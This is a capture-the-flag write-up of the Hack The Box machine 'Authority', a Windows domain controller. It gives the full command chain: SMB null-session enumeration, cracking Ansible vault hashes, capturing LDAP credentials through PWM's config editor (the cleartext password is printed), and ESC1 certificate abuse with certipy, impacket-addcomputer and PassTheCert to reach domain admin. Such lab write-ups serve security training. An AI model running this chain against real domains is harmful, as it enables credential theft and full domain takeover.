IP: 10.129.142.176

```
PORT     STATE SERVICE       REASON          VERSION
53/tcp   open  domain        syn-ack ttl 127 Simple DNS Plus
80/tcp   open  http          syn-ack ttl 127 Microsoft IIS httpd 10.0
|_http-server-header: Microsoft-IIS/10.0
|_http-title: IIS Windows Server
| http-methods: 
|_  Potentially risky methods: TRACE
88/tcp   open  kerberos-sec  syn-ack ttl 127 Microsoft Windows Kerberos (server time: 2026-12-05 02:55:18Z)
135/tcp  open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
139/tcp  open  netbios-ssn   syn-ack ttl 127 Microsoft Windows netbios-ssn
389/tcp  open  ldap          syn-ack ttl 127 Microsoft Windows Active Directory LDAP (Domain: authority.htb, Site: Default-First-Site-Name)
| ssl-cert: Subject: 
| Subject Alternative Name: othername: UPN:AUTHORITY$@htb.corp, DNS:authority.htb.corp, DNS:htb.corp, DNS:HTB
| Not valid before: 2022-08-09T23:03:21
|_Not valid after:  2024-08-09T23:13:21
|_ssl-date: 2026-12-05T02:56:08+00:00; -3h00m03s from scanner time.
445/tcp  open  microsoft-ds? syn-ack ttl 127
464/tcp  open  kpasswd5?     syn-ack ttl 127
593/tcp  open  ncacn_http    syn-ack ttl 127 Microsoft Windows RPC over HTTP 1.0
636/tcp  open  ssl/ldap      syn-ack ttl 127 Microsoft Windows Active Directory LDAP (Domain: authority.htb, Site: Default-First-Site-Name)
|_ssl-date: 2026-12-05T02:56:07+00:00; -3h00m04s from scanner time.
| ssl-cert: Subject: 
| Subject Alternative Name: othername: UPN:AUTHORITY$@htb.corp, DNS:authority.htb.corp, DNS:htb.corp, DNS:HTB
| Not valid before: 2022-08-09T23:03:21
|_Not valid after:  2024-08-09T23:13:21
3268/tcp open  ldap          syn-ack ttl 127 Microsoft Windows Active Directory LDAP (Domain: authority.htb, Site: Default-First-Site-Name)
| ssl-cert: Subject: 
| Subject Alternative Name: othername: UPN:AUTHORITY$@htb.corp, DNS:authority.htb.corp, DNS:htb.corp, DNS:HTB
| Not valid before: 2022-08-09T23:03:21
|_Not valid after:  2024-08-09T23:13:21
|_ssl-date: 2026-12-05T02:56:08+00:00; -3h00m03s from scanner time.
3269/tcp open  ssl/ldap      syn-ack ttl 127 Microsoft Windows Active Directory LDAP (Domain: authority.htb, Site: Default-First-Site-Name)
| ssl-cert: Subject: 
| Subject Alternative Name: othername: UPN:AUTHORITY$@htb.corp, DNS:authority.htb.corp, DNS:htb.corp, DNS:HTB
| Not valid before: 2022-08-09T23:03:21
|_Not valid after:  2024-08-09T23:13:21
|_ssl-date: 2026-12-05T02:56:07+00:00; -3h00m03s from scanner time.
5985/tcp open  http          syn-ack ttl 127 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
8443/tcp open  ssl/http      syn-ack ttl 127 Apache Tomcat (language: en)
|_http-title: Site doesn't have a title (text/html;charset=ISO-8859-1).
| tls-alpn: 
|_  h2
| ssl-cert: Subject: commonName=172.16.2.118
| Not valid before: 2026-12-03T02:52:37
|_Not valid after:  2028-12-04T14:31:01
|_ssl-date: TLS randomness does not represent time
Service Info: Host: AUTHORITY; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required
|_clock-skew: mean: -3h00m03s, deviation: 0s, median: -3h00m03s
| smb2-time: 
|   date: 2026-12-05T02:55:59
|_  start_date: N/A

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 57.89 seconds
```




port 80 is just a default IIS web.

but port 8443 we get a pwm login in page:

![](<images/Pasted image 20261204183432.png>)

so we focus on smb

```bash
smbclient -L //10.129.142.176/
```

![](<images/Pasted image 20261204180439.png>)

smb null log in is enabled and we can find 2 interesting shares: Development and Department Shares, initially we can only access Development after digging around we can find a set of credentials for ansible

![](<images/Pasted image 20261204183157.png>)


attempting to use the creds on the 8443 web we get nothing.

![](<images/Pasted image 20261204183855.png>)

from the SMB we pull a ansible.cfg this gives us a service username svc_pwm
![](<images/Pasted image 20261204184315.png>)
after digging around in the SMB we find the ansible vault creds 

![](<images/Pasted image 20261204191421.png>)


we can use a john module to turn them into crackable hashes

```bash
ansible2john <hashfile>
```

![](<images/Pasted image 20261204191536.png>)

once turned into this hash format and crack it with hashcat

![](<images/Pasted image 20261204191624.png>)

what we can do now we use the vault password to get the real passwords using ansbile-vault decrypt module and we get the following:

![](<images/Pasted image 20261204191911.png>)

now we can access the configuration manager inside the webserver using svc_pwm password

![](<images/Pasted image 20261204192608.png>)


from the web ui we can download a config file that can show us the ldap user:

![](<images/Pasted image 20261204192909.png>)

now there is a trick in this box that can be misleading, when you check for any creds against smb using nxc it will display them as correct.

![](<images/Pasted image 20261204193300.png>)

we can use this in our favor to check for if the usernames we've gotten are valid because valid usernames would show logon_failure when given a wrong password.

![](<images/Pasted image 20261204193440.png>)

in this case we see that svc_pwm is not a valid username

![](<images/Pasted image 20261204193513.png>)

but svc_ldap is a valid username in the machine, svc_pwm might be used for something else but is not an active user on the machine.

we can go back to poke around the webserver and we can now access the config editor. where we can edit ldap urls, so we try and see if it will hit us.

![](<images/Pasted image 20261204194204.png>)

(correcting my mistake use ldap not ldaps because you will get blob on your listener.)

and with that we get another password
![](<images/Pasted image 20261204194355.png>)


we can test them using nxc:

```bash
nxc smb authority.htb -u svc_ldap -p 'lDaP_1n_th3_cle4r!'
```

![](<images/Pasted image 20261204194527.png>)


we can attempt to do kerberoasting but that gets us nothing:
![](<images/Pasted image 20261204194801.png>)

we also check winrm and find that our user can winrm into the machine

![](<images/Pasted image 20261204201032.png>)

and that is user flag:

![](<images/Pasted image 20261204201141.png>)

we can now move on to certipy to do privesc.

```bash
certipy-ad find -u svc_ldap -p lDaP_1n_th3_cle4r! -dc-ip 10.129.142.176 -stdout -vulnerable
```


we can see that the machine is vulnerable to esc1
![](<images/Pasted image 20261204201350.png>)

for esc1 to work we need our user to have the power to create computers in the domain we can check this using nxc ldap that has a module which checks our user MachineAccountQuota

```bash
nxc ldap 10.129.142.176 -u svc_ldap -p 'lDaP_1n_th3_cle4r!' -M maq
```

and we can see our user has a MachineAccountQuota of 10:

![](<images/Pasted image 20261204201647.png>)

we can accomplish this using one of impacket modules called addcomputer

```bash
impacket-addcomputer 'authority.htb/svc_ldap' -method LDAPS -computer-name PWNED -computer-pass 'YouHaveBeenPwned!' -dc-ip 10.129.142.176
```

![](<images/Pasted image 20261204202032.png>)

(from here it gets complicated and I stopped taking screenshots)

with the computer created we can user certipy to get the administrators pfx file

```bash
certipy-ad req -username PWNED$ -password 'YouHaveBeenPwned!' -ca AUTHORITY-CA -template CorpVPN -dc-ip 10.129.142.176 -upn administrator@authority.htb
```

this will give us administrator.pfx.

normally with that we would run certipy auth to get the admin hash but we get this error "**KDC_ERR_PADATA_TYPE_NOSUPP**"

now from here you can get the root flag in many ways I did it like this:


researching this error we find that instead we need to use passthecert and we can accomplish that with this tool https://github.com/AlmondOffSec/PassTheCert

but we cant use administrator.pfx  we need to strip the key and the cert from the pfx file with certipy

```bash
certipy-ad cert -pfx administrator.pfx -nocert -out administrator.key
```
```bash
certipy-ad cert -pfx administrator.pfx -nokey -out administrator.crt
```

![](<images/Pasted image 20261204204454.png>)

with those two new files we can then use passthecert to get a ldap shell as the administrator, in that shell we are able to add svc_ldap to the administrators group


![](<images/Pasted image 20261204204747.png>)

once svc_ldap is in the admin group the box is done, we can winrm into the machine again using svc_ldap and grap the root flag

![](<images/Pasted image 20261204204845.png>)